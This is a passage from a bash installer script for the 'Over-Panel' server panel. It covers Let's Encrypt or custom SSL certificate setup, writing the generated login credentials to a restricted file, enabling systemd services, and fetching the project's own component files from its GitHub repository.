  if [[ -t 0 ]]; then
    echo ""
    echo -e "${CYAN}═══════════════════════════════════════════${PLAIN}"
    echo -e "${CYAN}     SSL Certificate Setup (RECOMMENDED)   ${PLAIN}"
    echo -e "${CYAN}═══════════════════════════════════════════${PLAIN}"
    echo -e "SSL is strongly recommended. Skip only if a reverse proxy"
    echo -e "or SSH tunnel handles TLS for you."
    echo -e "Let's Encrypt now supports both domains and IP addresses!"
    echo ""
    echo -e "Choose SSL certificate setup method:"
    echo -e "1. Let's Encrypt for Domain (90-day validity, auto-renews)"
    echo -e "2. Let's Encrypt for IP Address (6-day validity, auto-renews)"
    echo -e "3. Custom SSL Certificate (Path to existing files)"
    echo -e "4. Skip SSL (advanced — behind reverse proxy / SSH tunnel only)"
    echo -e "${YELLOW}Note: Options 1 & 2 require port 80 open. Option 3 requires manual paths.${PLAIN}"
    echo -e "${YELLOW}Note: Option 4 serves the panel over plain HTTP — only safe behind nginx/Caddy or an SSH tunnel.${PLAIN}"
    read -rp "Choose an option (default 2 for IP): " SSL_CHOICE || true
    SSL_CHOICE="${SSL_CHOICE:-2}"
  fi

  case "$SSL_CHOICE" in
    1)
      read -rp "Enter your domain pointing to ${PUB_IP}: " CERT_DOMAIN || true
      if [[ -n "${CERT_DOMAIN:-}" ]]; then
        read -rp "Port to use for ACME HTTP-01 listener (default 80): " ACME_PORT || true
        ACME_PORT="${ACME_PORT:-80}"
        if is_port_in_use "$ACME_PORT"; then
          echo -e "${RED}Port ${ACME_PORT} is already in use. Skipping SSL setup for now.${PLAIN}"
        elif install_acme; then
          CERT_DIR="/root/cert/${CERT_DOMAIN}"
          mkdir -p "$CERT_DIR"
          echo -e "${CYAN}Issuing domain certificate for ${CERT_DOMAIN}...${PLAIN}"
          if /root/.acme.sh/acme.sh --issue --server letsencrypt --standalone --httpport "$ACME_PORT" \
               --keylength ec-256 -d "$CERT_DOMAIN" --force && \
             /root/.acme.sh/acme.sh --install-cert -d "$CERT_DOMAIN" --ecc \
               --key-file "$CERT_DIR/privkey.pem" \
               --fullchain-file "$CERT_DIR/fullchain.pem" \
               --reloadcmd "systemctl restart over-panel 2>/dev/null || true"; then
            apply_panel_cert "$CERT_DIR/fullchain.pem" "$CERT_DIR/privkey.pem"
            SCHEME="https"
            HOST_DISPLAY="$CERT_DOMAIN"
            SSL_STATUS="Enabled and configured (Let's Encrypt Domain)"
            echo -e "${GREEN}✓ Let's Encrypt domain certificate configured successfully${PLAIN}"
          else
            echo -e "${YELLOW}⚠ Domain SSL issuance failed; continuing with HTTP.${PLAIN}"
          fi
        fi
      fi
      ;;
    2)
      echo -e "${CYAN}Using Let's Encrypt for IP certificate (shortlived profile)...${PLAIN}"
      read -rp "Is ${PUB_IP} the correct incoming public IPv4 address for this server? [Default y]: " CONFIRM_IP || true
      CONFIRM_IP="${CONFIRM_IP:-y}"
      CERT_IP="$PUB_IP"
      if [[ "${CONFIRM_IP,,}" != "y" ]]; then
        read -rp "Enter the public IPv4 address for this server: " CUSTOM_IP || true
        if [[ -n "${CUSTOM_IP:-}" ]]; then
          CERT_IP="$CUSTOM_IP"
        fi
      fi

      read -rp "Do you have an IPv6 address to include? (leave empty to skip): " CERT_IPV6 || true
      echo -e "${CYAN}Setting up Let's Encrypt IP certificate (shortlived profile)...${PLAIN}"
      echo -e "Note: IP certificates are valid for ~6 days and will auto-renew."
      echo -e "Default listener is port 80. If you choose another port, ensure external port 80 forwards to it."

      if install_acme; then
        read -rp "Port to use for ACME HTTP-01 listener (default 80): " ACME_PORT || true
        ACME_PORT="${ACME_PORT:-80}"
        echo -e "Using port ${ACME_PORT} for standalone validation."
        if is_port_in_use "$ACME_PORT"; then
          echo -e "${RED}Port ${ACME_PORT} is already in use. Skipping SSL setup for now.${PLAIN}"
        else
          echo -e "${GREEN}Port ${ACME_PORT} is free and ready for standalone validation.${PLAIN}"
          CERT_DIR="/root/cert/ip"
          mkdir -p "$CERT_DIR"
          ACME_DOMAINS=(-d "$CERT_IP")
          if [[ -n "${CERT_IPV6:-}" ]]; then
            ACME_DOMAINS+=(-d "$CERT_IPV6")
          fi

          echo -e "${CYAN}Issuing IP certificate for ${CERT_IP}...${PLAIN}"
          if /root/.acme.sh/acme.sh --issue --server letsencrypt --standalone --httpport "$ACME_PORT" \
               --keylength ec-256 --certificate-profile shortlived --days 6 "${ACME_DOMAINS[@]}" --force && \
             /root/.acme.sh/acme.sh --install-cert -d "$CERT_IP" --ecc \
               --key-file "$CERT_DIR/privkey.pem" \
               --fullchain-file "$CERT_DIR/fullchain.pem" \
               --reloadcmd "systemctl restart over-panel 2>/dev/null || true"; then
            apply_panel_cert "$CERT_DIR/fullchain.pem" "$CERT_DIR/privkey.pem"
            SCHEME="https"
            HOST_DISPLAY="$CERT_IP"
            SSL_STATUS="Enabled and configured (Let's Encrypt IP)"
            echo -e "${GREEN}IP certificate installed and configured successfully!${PLAIN}"
            echo -e "Certificate valid for ~6 days, auto-renews via acme.sh cron job."
            echo -e "${GREEN}✓ Let's Encrypt IP certificate configured successfully${PLAIN}"
          else
            echo -e "${YELLOW}⚠ IP SSL issuance failed (verify port ${ACME_PORT} is open); continuing with HTTP.${PLAIN}"
          fi
        fi
      fi
      ;;
    3)
      read -rp "Enter path to fullchain certificate (.pem/.crt): " CUSTOM_CERT || true
      read -rp "Enter path to private key (.pem/.key): " CUSTOM_KEY || true
      if [[ -f "${CUSTOM_CERT:-}" && -f "${CUSTOM_KEY:-}" ]]; then
        apply_panel_cert "$CUSTOM_CERT" "$CUSTOM_KEY"
        SCHEME="https"
        SSL_STATUS="Enabled and configured (Custom Certificate)"
        echo -e "${GREEN}✓ Custom SSL certificate configured successfully${PLAIN}"
      else
        echo -e "${YELLOW}⚠ Certificate or key file not found; continuing with HTTP.${PLAIN}"
      fi
      ;;
    *)
      echo -e "${YELLOW}Skipping SSL setup. You can enable it later in Domains & SSL Studio.${PLAIN}"
      ;;
  esac

  cat >"${DB_DIR}/install-result.env" <<EOF
USERNAME=${GEN_USER}
PASSWORD=${GEN_PASS}
PORT=${PANEL_PORT}
WEB_BASE_PATH=${GEN_PATH}
DATABASE=${DB_DIR}/over-panel.db
ACCESS_URL=${SCHEME}://${HOST_DISPLAY}:${PANEL_PORT}/${GEN_PATH}
EOF
  chmod 600 "${DB_DIR}/install-result.env"

  echo ""
  echo -e "${GREEN}═══════════════════════════════════════════${PLAIN}"
  echo -e "${GREEN}     Panel Installation Complete!          ${PLAIN}"
  echo -e "${GREEN}═══════════════════════════════════════════${PLAIN}"
  echo -e "Username:    ${YELLOW}${GEN_USER}${PLAIN}"
  echo -e "Password:    ${YELLOW}${GEN_PASS}${PLAIN}"
  echo -e "Port:        ${YELLOW}${PANEL_PORT}${PLAIN}"
  echo -e "WebBasePath: ${YELLOW}${GEN_PATH}${PLAIN}"
  echo -e "Database:    ${CYAN}SQLite (${DB_DIR}/over-panel.db)${PLAIN}"
  echo -e "Access URL:  ${CYAN}${SCHEME}://${HOST_DISPLAY}:${PANEL_PORT}/${GEN_PATH}${PLAIN}"
  echo -e "${GREEN}═══════════════════════════════════════════${PLAIN}"
  echo -e "${YELLOW}⚠ IMPORTANT: Save these credentials securely!${PLAIN}"
  echo -e "${YELLOW}⚠ SSL Certificate: ${SSL_STATUS}${PLAIN}"
  echo -e "Install result written to ${DB_DIR}/install-result.env (mode 600)."
  echo -e "Start migrating database..."
  OP_DB_FOLDER="$DB_DIR" OP_BIN_FOLDER="${INSTALL_DIR}/bin" "$INSTALL_DIR/over-panel" migrate >/dev/null 2>&1 || true
  echo -e "Migration done!"
else
  echo -e "${GREEN}Existing database detected — preserving credentials & migrating...${PLAIN}"
  OP_DB_FOLDER="$DB_DIR" OP_BIN_FOLDER="${INSTALL_DIR}/bin" "$INSTALL_DIR/over-panel" migrate >/dev/null 2>&1 || true
fi

echo -e "Setting up systemd unit..."
systemctl daemon-reload
systemctl enable over-panel overpanel-reseller-sync.timer overpanel-iplimit.timer overpanel-direct-watch.timer >/dev/null 2>&1 || true
systemctl restart over-panel
# === OP_V140_FULL_SYNC_START ===
OP_DIR="${INSTALL_DIR:-/usr/local/over-panel}"
OP_RAW="https://raw.githubusercontent.com/ibooplay/Over-Panel/main"
OP_BUST="$(date +%s)"
mkdir -p "${OP_DIR}/dist"
_op_get(){ local r="$1" d="$2" m="${3:-}" z="${4:-100}"; if [[ -f "$d" ]] && [[ $(wc -c < "$d" 2>/dev/null || echo 0) -ge "$z" ]] && { [[ -z "$m" ]] || grep -q "$m" "$d" 2>/dev/null; }; then return 0; fi; curl -fsSL --retry 5 "${OP_RAW}/${r}?t=${OP_BUST}" -o "${d}.tmp" && mv -f "${d}.tmp" "$d" || rm -f "${d}.tmp"; }
_op_get "ov_online_badge.js" "${OP_DIR}/ov_online_badge.js" "OP_V151_ROUTE_RECOVER" 100000
_op_get "overpanel-reseller.py" "${OP_DIR}/overpanel-reseller.py" "has_assign_op" 50000
_op_get "reseller_portal.html" "${OP_DIR}/reseller_portal.html" "OP_MOBILE_NAV_FIX_START" 100000
_op_get "dist/openapi.json" "${OP_DIR}/dist/openapi.json" '"openapi"' 50000
cp -f "${OP_DIR}/dist/openapi.json" "${OP_DIR}/openapi.json" 2>/dev/null || true
_op_get "overpanel-online-api.py" "${OP_DIR}/overpanel-online-api.py" "OP_RESELLER_CLEAN_NGX_V2" 20000
_op_get "overpanel-online-api.service" "${OP_DIR}/overpanel-online-api.service" "overpanel-online-api.py" 50
[[ -s "${OP_DIR}/overpanel-online-api.py" ]] && install -m 755 "${OP_DIR}/overpanel-online-api.py" /usr/local/bin/overpanel-online-api.py
[[ -s "${OP_DIR}/overpanel-online-api.service" ]] && cp -f "${OP_DIR}/overpanel-online-api.service" /etc/systemd/system/overpanel-online-api.service
chmod 755 "${OP_DIR}/overpanel-reseller.py" 2>/dev/null || true
command -v nginx >/dev/null 2>&1 || { command -v apt-get >/dev/null 2>&1 && DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=30 update -qq && DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=30 install -y -qq nginx python3; } >/dev/null 2>&1 || true
systemctl daemon-reload >/dev/null 2>&1 || true
systemctl enable --now nginx >/dev/null 2>&1 || true
systemctl enable over-panel overpanel-online-api.service overpanel-reseller-sync.timer overpanel-iplimit.timer overpanel-direct-watch.timer >/dev/null 2>&1 || true
systemctl restart overpanel-online-api.service >/dev/null 2>&1 || true
sleep 2
if [[ -f /etc/nginx/conf.d/overpanel-online-badge.conf ]]; then
  sed -i 's|/__ov_badge\.js?v=[^"]*|/__ov_badge.js?v='"${LATEST_TAG:-v1.4.0}-${OP_BUST}"'|g' /etc/nginx/conf.d/overpanel-online-badge.conf 2>/dev/null || true
  nginx -t >/dev/null 2>&1 && systemctl reload nginx >/dev/null 2>&1 || true
fi
systemctl restart over-panel >/dev/null 2>&1 || true
echo "${LATEST_TAG:-v1.4.0}" > "${OP_DIR}/VERSION" 2>/dev/null || true
# === OP_V140_FULL_SYNC_END ===
CACHE_VER="${LATEST_TAG}-$(date +%s)"
if [[ -f /usr/local/bin/overpanel-online-api.py ]]; then
  sed -i -E "s/__ov_badge\.js\?v=[A-Za-z0-9._-]+/__ov_badge.js?v=${CACHE_VER}/g" /usr/local/bin/overpanel-online-api.py 2>/dev/null || true
  sed -i 's/public, max-age=31536000, immutable/no-cache, must-revalidate/g' /usr/local/bin/overpanel-online-api.py /etc/nginx/conf.d/overpanel-online-badge.conf 2>/dev/null || true
  sed -i -E "s/__ov_badge\.js\?v=[A-Za-z0-9._-]+/__ov_badge.js?v=${CACHE_VER}/g" /etc/nginx/conf.d/overpanel-online-badge.conf 2>/dev/null || true
  systemctl restart overpanel-online-api.service >/dev/null 2>&1 || true
  nginx -t >/dev/null 2>&1 && systemctl reload nginx >/dev/null 2>&1 || true
fi
systemctl start overpanel-reseller-sync.timer overpanel-iplimit.timer overpanel-direct-watch.timer >/dev/null 2>&1 || true
rm -rf /tmp/over-panel-pkg

echo -e "${GREEN}Over-Panel ${LATEST_TAG} installation finished, it is running now...${PLAIN}"
print_control_menu
